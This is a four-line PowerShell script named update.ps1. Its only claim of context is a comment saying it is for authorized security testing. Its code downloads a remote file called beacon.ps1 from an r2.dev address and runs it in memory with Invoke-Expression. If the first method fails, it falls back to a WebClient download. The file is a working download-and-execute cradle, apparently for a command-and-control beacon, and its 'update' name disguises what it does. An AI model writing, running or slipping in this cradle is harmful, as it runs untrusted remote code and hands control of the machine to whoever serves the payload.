# update.ps1 - authorized security testing only
$u = 'https://pub-e411c31b7a01430e9deac7e1607daf70.r2.dev/beacon.ps1'
try { IEX (Invoke-WebRequest -Uri $u -UseBasicParsing).Content }
catch { IEX (New-Object Net.WebClient).DownloadString($u) }
